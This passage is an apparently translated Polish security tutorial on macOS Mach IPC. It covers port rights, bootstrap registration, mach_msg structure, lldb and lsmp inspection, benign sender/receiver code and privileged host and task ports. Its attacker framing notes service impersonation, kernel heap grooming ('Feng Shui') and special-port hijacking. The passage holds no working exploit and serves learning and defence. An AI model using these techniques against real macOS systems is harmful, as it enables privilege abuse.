# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - Komunikacja międzyprocesowa

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Komunikacja Mach za pomocą portów

### <span class="translation-source-anchor" id="basic-information"></span>Podstawowe informacje

Mach używa **zadań** jako **najmniejszej jednostki** współdzielenia zasobów, a każde zadanie może zawierać **wiele wątków**. Te **zadania i wątki są odwzorowane w relacji 1:1 na procesy i wątki POSIX**.

Komunikacja między zadaniami odbywa się za pośrednictwem międzyprocesowej komunikacji Mach (IPC), wykorzystującej kanały komunikacji jednokierunkowej. **Wiadomości są przesyłane między portami**, które działają jak **kolejki wiadomości** zarządzane przez jądro.

**Port** jest **podstawowym** elementem IPC Mach. Można go używać do **wysyłania i odbierania** wiadomości.

Każdy proces ma **tablicę IPC**, w której można znaleźć **porty Mach procesu**. Nazwa portu Mach jest w rzeczywistości liczbą (wskaźnikiem do obiektu jądra).

Proces może również wysłać nazwę portu wraz z niektórymi prawami **do innego zadania**, a jądro sprawi, że ten wpis pojawi się w **tablicy IPC drugiego zadania**.

### <span class="translation-source-anchor" id="port-rights"></span>Prawa do portów

Prawa do portów, które określają, jakie operacje może wykonywać zadanie, mają kluczowe znaczenie dla tej komunikacji. Możliwe **prawa do portów** to ([definicje stąd](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Prawo odbioru**, które pozwala odbierać wiadomości wysłane do portu. Porty Mach to kolejki MPSC (wielu producentów, jeden konsument), co oznacza, że w całym systemie może istnieć tylko **jedno prawo odbioru dla każdego portu** (w przeciwieństwie do potoków, gdzie wiele procesów może mieć deskryptory plików do końca odczytu tego samego potoku).
  - **Zadanie posiadające prawo odbioru** może odbierać wiadomości i **tworzyć prawa wysyłania**, co pozwala mu wysyłać wiadomości. Początkowo tylko **własne zadanie ma prawo odbioru dla swojego portu**.
  - Jeśli właściciel prawa odbioru **zakończy działanie** lub je usunie, **prawo wysyłania staje się bezużyteczne (martwa nazwa).**
- **Prawo wysyłania**, które pozwala wysyłać wiadomości do portu.
  - Prawo wysyłania można **sklonować**, dzięki czemu zadanie posiadające takie prawo może je sklonować i **przekazać trzeciemu zadaniu**.
  - Pamiętaj, że **prawa do portów** można również **przekazywać** za pośrednictwem wiadomości Mach.
- **Prawo jednorazowego wysłania**, które pozwala wysłać jedną wiadomość do portu, po czym znika.
  - Tego prawa **nie można** **sklonować**, ale można je **przenieść**.
- **Prawo do zestawu portów**, które oznacza _zestaw portów_, a nie pojedynczy port. Pobranie wiadomości z zestawu portów powoduje pobranie wiadomości z jednego z zawartych w nim portów. Zestawów portów można używać do nasłuchiwania jednocześnie na kilku portach, podobnie jak `select`/`poll`/`epoll`/`kqueue` w systemie Unix.
- **Martwa nazwa**, która nie jest rzeczywistym prawem do portu, a jedynie symbolem zastępczym. Gdy port zostaje zniszczony, wszystkie istniejące prawa do tego portu zmieniają się w martwe nazwy.

**Zadania mogą przekazywać innym prawa SEND**, umożliwiając im odsyłanie wiadomości. **Prawa SEND można również klonować, dzięki czemu zadanie może powielić prawo i przekazać je trzeciemu zadaniu**. To, w połączeniu z procesem pośredniczącym znanym jako **serwer bootstrap**, umożliwia skuteczną komunikację między zadaniami.

### <span class="translation-source-anchor" id="file-ports"></span>Porty plików

Porty plików umożliwiają hermetyzowanie deskryptorów plików w portach Mach (przy użyciu praw do portów Mach). Można utworzyć `fileport` z danego deskryptora pliku za pomocą `fileport_makeport`, a następnie utworzyć deskryptor pliku z `fileport` za pomocą `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Nawiązywanie komunikacji

Jak wspomniano wcześniej, można przesyłać prawa za pomocą wiadomości Mach, jednak **nie można wysłać prawa bez posiadania już prawa** do wysłania wiadomości Mach. Jak zatem nawiązuje się pierwszą komunikację?

W tym celu bierze udział **serwer bootstrap** (**launchd** w systemie Mac), ponieważ **każdy może uzyskać prawo SEND do serwera bootstrap**. Można więc poprosić go o prawo do wysłania wiadomości do innego procesu:

1. Zadanie **A** tworzy **nowy port**, uzyskując do niego **prawo RECEIVE**.
2. Zadanie **A**, jako posiadacz prawa RECEIVE, **generuje prawo SEND dla portu**.
3. Zadanie **A** nawiązuje **połączenie** z **serwerem bootstrap** i **wysyła mu prawo SEND** do portu utworzonego na początku.
   - Pamiętaj, że każdy może uzyskać prawo SEND do serwera bootstrap.
4. Zadanie A wysyła do serwera bootstrap komunikat `bootstrap_register`, aby **powiązać dany port z nazwą**, taką jak `com.apple.taska`
5. Zadanie **B** komunikuje się z **serwerem bootstrap**, aby wykonać bootstrapowe **wyszukiwanie** nazwy usługi (`bootstrap_lookup`). Aby serwer bootstrap mógł odpowiedzieć, zadanie B wyśle mu w komunikacie wyszukiwania **prawo SEND do portu utworzonego wcześniej**. Jeśli wyszukiwanie zakończy się powodzeniem, **serwer sklonuje prawo SEND** otrzymane od zadania A i **przekaże je zadaniu B**.
   - Pamiętaj, że każdy może uzyskać prawo SEND do serwera bootstrap.
6. Dzięki temu prawu SEND **zadanie B** może **wysyłać** **wiadomości** **do zadania A**.
7. W przypadku komunikacji dwukierunkowej zadanie **B** zazwyczaj tworzy nowy port z prawem **RECEIVE** i prawem **SEND**, a następnie przekazuje **prawo SEND zadaniu A**, aby mogło ono wysyłać wiadomości do ZADANIA B (komunikacja dwukierunkowa).

Serwer bootstrap **nie może uwierzytelnić** nazwy usługi podanej przez zadanie. Oznacza to, że **zadanie** może potencjalnie **podszyć się pod dowolne zadanie systemowe**, na przykład fałszywie **podając nazwę usługi autoryzacyjnej**, a następnie zatwierdzając każde żądanie.

Następnie Apple zapisuje **nazwy usług dostarczanych przez system** w bezpiecznych plikach konfiguracyjnych znajdujących się w katalogach chronionych przez **SIP**: `/System/Library/LaunchDaemons` i `/System/Library/LaunchAgents`. Obok każdej nazwy usługi zapisywany jest również **powiązany plik binarny**. Serwer bootstrap tworzy i przechowuje **prawo RECEIVE dla każdej z tych nazw usług**.

W przypadku tych predefiniowanych usług **proces wyszukiwania przebiega nieco inaczej**. Gdy wyszukiwana jest nazwa usługi, launchd dynamicznie uruchamia usługę. Nowy przebieg wygląda następująco:

- Zadanie **B** rozpoczyna bootstrapowe **wyszukiwanie** nazwy usługi.
- **launchd** sprawdza, czy zadanie działa, a jeśli nie — **uruchamia** je.
- Zadanie **A** (usługa) wykonuje **bootstrapowe zgłoszenie się** (`bootstrap_check_in()`). W tym momencie serwer **bootstrap** tworzy prawo SEND, zachowuje je i **przekazuje prawo RECEIVE zadaniu A**.
- launchd klonuje **prawo SEND i wysyła je zadaniu B**.
- Zadanie **B** tworzy nowy port z prawem **RECEIVE** i prawem **SEND**, a następnie przekazuje **prawo SEND zadaniu A** (usłudze), aby mogło ono wysyłać wiadomości do ZADANIA B (komunikacja dwukierunkowa).

Ten proces dotyczy jednak tylko predefiniowanych zadań systemowych. Zadania niesystemowe nadal działają w opisany wcześniej sposób, co potencjalnie może umożliwiać podszywanie się pod inne zadania.

> [!CAUTION]
> Dlatego launchd nigdy nie powinien ulec awarii, w przeciwnym razie awarii ulegnie cały system.

### <span class="translation-source-anchor" id="a-mach-message"></span>Wiadomość Mach

[Więcej informacji znajdziesz tutaj](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Funkcja `mach_msg`, będąca w istocie wywołaniem systemowym, służy do wysyłania i odbierania wiadomości Mach. Funkcja wymaga, aby wiadomość do wysłania została przekazana jako pierwszy argument. Wiadomość ta musi zaczynać się od struktury `mach_msg_header_t`, po której następuje właściwa treść wiadomości. Struktura jest zdefiniowana następująco:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Procesy posiadające _**prawo odbioru**_ mogą odbierać wiadomości na porcie Mach. Z kolei **nadawcom** przyznaje się _**prawo wysyłania**_ lub _**prawo jednorazowego wysłania**_. Prawo jednorazowego wysłania służy wyłącznie do wysłania pojedynczej wiadomości, po czym staje się nieważne.<sup>[[11]](#references)</sup>

Początkowe pole **`msgh_bits`** jest mapą bitową:

- Pierwszy bit (najbardziej znaczący) służy do wskazania, że wiadomość jest złożona (więcej na ten temat poniżej)
- Trzeci i czwarty są używane przez jądro
- **5 najmniej znaczących bitów drugiego bajtu** można wykorzystać do **voucher**: innego rodzaju portu służącego do wysyłania par klucz/wartość.
- **5 najmniej znaczących bitów trzeciego bajtu** można wykorzystać do **portu lokalnego**
- **5 najmniej znaczących bitów czwartego bajtu** można wykorzystać do **portu zdalnego**

Typy, które można określić dla portów voucher, lokalnego i zdalnego, to (z [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Na przykład `MACH_MSG_TYPE_MAKE_SEND_ONCE` można użyć, aby **wskazać**, że dla tego portu należy utworzyć i przekazać **prawo** typu **send-once**. Można też określić `MACH_PORT_NULL`, aby uniemożliwić odbiorcy udzielenie odpowiedzi.

Aby umożliwić łatwą **komunikację dwukierunkową**, proces może określić **mach port** w **nagłówku** wiadomości mach, nazywany _portem odpowiedzi_ (**`msgh_local_port`**), na który **odbiorca** wiadomości może **wysłać odpowiedź** na tę wiadomość.

> [!TIP]
> Zwróć uwagę, że ten rodzaj komunikacji dwukierunkowej jest używany w wiadomościach XPC, które oczekują odpowiedzi (`xpc_connection_send_message_with_reply` i `xpc_connection_send_message_with_reply_sync`). Zwykle jednak, jak wyjaśniono wcześniej, **tworzone są różne porty**, aby umożliwić komunikację dwukierunkową.

Pozostałe pola nagłówka wiadomości to:

- `msgh_size`: rozmiar całego pakietu.
- `msgh_remote_port`: port, na który wysyłana jest ta wiadomość.
- `msgh_voucher_port`: [vouchery mach](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: identyfikator tej wiadomości, interpretowany przez odbiorcę.

> [!CAUTION]
> Zwróć uwagę, że **wiadomości mach są wysyłane przez `mach port`**, czyli wbudowany w jądro mach kanał komunikacyjny z **jednym odbiorcą** i **wieloma nadawcami**. **Wiele procesów** może **wysyłać wiadomości** do portu mach, ale w danej chwili tylko **jeden proces może je odczytywać**.

Wiadomości składają się z nagłówka **`mach_msg_header_t`**, po którym następują **treść** oraz **stopka** (jeśli występuje); mogą też przyznawać uprawnienie do udzielenia odpowiedzi. W takich przypadkach jądro musi jedynie przekazać wiadomość z jednego zadania do drugiego.

**Stopka** to **informacje dodawane do wiadomości przez jądro** (nie można ich ustawić po stronie użytkownika), o które można poprosić przy odbieraniu wiadomości za pomocą flag `MACH_RCV_TRAILER_<trailer_opt>` (można zażądać różnych informacji).

#### <span class="translation-source-anchor" id="complex-messages"></span>Wiadomości złożone

Istnieją jednak inne, bardziej **złożone** wiadomości, takie jak te, które przekazują dodatkowe prawa do portów lub udostępniają pamięć; w ich przypadku jądro musi również przesłać te obiekty do odbiorcy. W takich przypadkach ustawiany jest najbardziej znaczący bit nagłówka `msgh_bits`.

Deskryptory, które można przekazać, są zdefiniowane w [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

W 32 bitach wszystkie deskryptory mają 12 B, a typ deskryptora znajduje się w 11. bajcie. W 64 bitach rozmiary są różne.

> [!CAUTION]
> Jądro kopiuje deskryptory z jednego zadania do drugiego, ale najpierw **tworzy kopię w pamięci jądra**. Ta technika, znana jako „Feng Shui”, była wykorzystywana w kilku exploitach, aby **jądro kopiowało dane w swojej pamięci**, skłaniając proces do wysyłania deskryptorów do samego siebie. Proces może wtedy odbierać wiadomości (jądro je zwolni).
>
> Możliwe jest również **wysyłanie praw do portów do podatnego procesu** — prawa do portów po prostu pojawią się w procesie (nawet jeśli nie obsługuje ich).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>API portów Mac

Pamiętaj, że porty są powiązane z przestrzenią nazw zadania, więc aby utworzyć port lub go wyszukać, odpytuje się również przestrzeń nazw zadania (więcej informacji w `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Utwórz** port.
  - `mach_port_allocate` może również utworzyć **zestaw portów**: prawo odbioru dla grupy portów. Po odebraniu wiadomości wskazywany jest port, z którego pochodzi.
- `mach_port_allocate_name`: Zmień nazwę portu (domyślnie jest to 32-bitowa liczba całkowita)
- `mach_port_names`: Pobierz nazwy portów z celu
- `mach_port_type`: Pobierz prawa zadania do danej nazwy
- `mach_port_rename`: Zmień nazwę portu (jak dup2 dla FD)
- `mach_port_allocate`: Przydziel nowy RECEIVE, PORT_SET lub DEAD_NAME
- `mach_port_insert_right`: Utwórz nowe prawo do portu, dla którego masz RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Funkcje używane do **wysyłania i odbierania komunikatów Mach**. Wersja overwrite pozwala określić inny bufor do odbioru komunikatu (druga wersja po prostu używa ponownie tego samego bufora).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Debugowanie mach_msg

Ponieważ funkcje **`mach_msg`** i **`mach_msg_overwrite`** służą do wysyłania i odbierania komunikatów, ustawienie na nich punktu przerwania pozwoli sprawdzić wysyłane i odbierane komunikaty.

Na przykład rozpocznij debugowanie dowolnej aplikacji, którą możesz debugować, ponieważ załaduje ona **`libSystem.B`, które użyje tej funkcji**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Aby uzyskać argumenty **`mach_msg`**, sprawdź rejestry. Oto argumenty (z [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Pobierz wartości z rejestrów:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Zbadaj nagłówek wiadomości, sprawdzając pierwszy argument:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Ten typ `mach_msg_bits_t` jest bardzo często używany, aby umożliwić odpowiedź.

### <span class="translation-source-anchor" id="enumeruj-porty"></span><span class="translation-source-anchor" id="enumerate-ports"></span>Enumerowanie portów

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

**Nazwa** jest domyślną nazwą nadaną portowi (zwróć uwagę, jak **zwiększa się** w pierwszych 3 bajtach). **`ipc-object`** jest **zaciemnionym** unikalnym **identyfikatorem** portu.\
Zwróć też uwagę, że porty mające tylko uprawnienie **`send`** **wskazują jego właściciela** (nazwa portu + pid).\
Zwróć też uwagę na użycie **`+`** do wskazania **innych zadań połączonych z tym samym portem**.

Można też użyć [**procesxp**](https://www.newosxbook.com/tools/procexp.html), aby zobaczyć również **zarejestrowane nazwy usług** (przy wyłączonym SIP ze względu na konieczność użycia `com.apple.system-task-port`):

```
procesp 1 ports
```

Możesz zainstalować to narzędzie w iOS, pobierając je z [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Przykład kodu

Zwróć uwagę, jak **nadawca** **alokuje** port, tworzy **prawo do wysyłania** dla nazwy `org.darlinghq.example` i wysyła je do **serwera bootstrap**, podczas gdy nadawca zażądał **prawa do wysyłania** dla tej nazwy i użył go do **wysłania wiadomości**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="uprzywilejowane-porty"></span><span class="translation-source-anchor" id="privileged-ports"></span>Porty uprzywilejowane

Niektóre specjalne porty pozwalają zadaniu **wykonywać określone wrażliwe działania lub uzyskiwać dostęp do określonych wrażliwych danych**, gdy ma ono do nich uprawnienia **SEND**. Porty te są interesujące z perspektywy atakującego zarówno ze względu na ich możliwości, jak i możliwość **współdzielenia uprawnień SEND między zadaniami**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Specjalne porty hosta

Porty te są reprezentowane przez liczbę.

Uprawnienia **SEND** można uzyskać, wywołując **`host_get_special_port`**, a uprawnienia **RECEIVE** — wywołując **`host_set_special_port`**. Jednak oba wywołania wymagają portu **`host_priv`**, do którego dostęp ma tylko root. Co więcej, w przeszłości root mógł wywołać **`host_set_special_port`** i przejąć dowolny port, co pozwalało na przykład ominąć podpisywanie kodu przez przejęcie `HOST_KEXTD_PORT` (obecnie zapobiega temu SIP).

Porty te są podzielone na 2 grupy: **pierwsze 7 portów należy do jądra** — są to: 1 `HOST_PORT`, 2 `HOST_PRIV_PORT`, 3 `HOST_IO_MASTER_PORT` oraz 7 `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Porty zaczynające się **od** numeru **8** **należą do demonów systemowych** i można je znaleźć w deklaracjach w pliku [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Port hosta**: Jeśli proces ma uprawnienie **SEND** do tego portu, może uzyskiwać **informacje** o **systemie**, wywołując jego procedury, takie jak:
  - `host_processor_info`: Uzyskiwanie informacji o procesorze
  - `host_info`: Uzyskiwanie informacji o hoście
  - `host_virtual_physical_table_info`: Tablica stron wirtualnych/fizycznych (wymaga MACH_VMDEBUG)
  - `host_statistics`: Uzyskiwanie statystyk hosta
  - `mach_memory_info`: Uzyskiwanie układu pamięci jądra
- **Port Host Priv**: Proces z uprawnieniem **SEND** do tego portu może wykonywać **uprzywilejowane działania**, takie jak wyświetlanie danych rozruchowych lub próba załadowania rozszerzenia jądra. **Proces musi działać jako root**, aby uzyskać to uprawnienie.
  - Ponadto, aby wywołać API **`kext_request`**, wymagane są inne uprawnienia **`com.apple.private.kext*`**, które są nadawane wyłącznie plikom binarnym Apple.
  - Można wywołać także inne procedury:
    - `host_get_boot_info`: Uzyskiwanie `machine_boot_info()`
    - `host_priv_statistics`: Uzyskiwanie uprzywilejowanych statystyk
    - `vm_allocate_cpm`: Alokowanie ciągłej pamięci fizycznej
    - `host_processors`: Prawo do wysyłania do procesorów hosta
    - `mach_vm_wire`: Utrwalanie pamięci w RAM
  - Ponieważ **root** może uzyskać dostęp do tego uprawnienia, może wywołać `host_set_[special/exception]_port[s]`, aby **przejąć specjalne porty hosta lub porty wyjątków**.

Można **wyświetlić wszystkie specjalne porty hosta**, uruchamiając:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>Specjalne porty zadań

Są to porty zarezerwowane dla powszechnie znanych usług. Można je pobierać/ustawiać, wywołując `task_[get/set]_special_port`. Można je znaleźć w `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

Z [tego miejsca](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[prawo SEND task-self]: Port używany do kontrolowania tego zadania. Służy do wysyłania wiadomości wpływających na zadanie. Jest to port zwracany przez **mach_task_self (zob. Porty zadań poniżej)**.
- **TASK_BOOTSTRAP_PORT**\[prawo SEND bootstrap]: Port bootstrap zadania. Służy do wysyłania wiadomości z żądaniem zwrócenia portów innych usług systemowych.
- **TASK_HOST_NAME_PORT**\[prawo SEND host-self]: Port używany do żądania informacji o hoście, w którym znajduje się zadanie. Jest to port zwracany przez **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[prawo SEND ledger]: Port wskazujący źródło, z którego to zadanie pobiera przypiętą pamięć jądra.
- **TASK_PAGED_LEDGER_PORT**\[prawo SEND ledger]: Port wskazujący źródło, z którego to zadanie pobiera domyślną pamięć zarządzaną.

### <span class="translation-source-anchor" id="task-ports"></span>Porty zadań

Pierwotnie Mach nie miał „procesów”, lecz „zadania”, które uznawano raczej za kontenery wątków. Gdy Mach został połączony z BSD, **każde zadanie powiązano z procesem BSD**. Dlatego każdy proces BSD ma szczegóły niezbędne, by być procesem, a każde zadanie Mach ma również swoje wewnętrzne mechanizmy (z wyjątkiem nieistniejącego pid 0, czyli `kernel_task`).

Istnieją dwie bardzo interesujące funkcje związane z tym zagadnieniem:<sup>[[7]](#references)</sup>

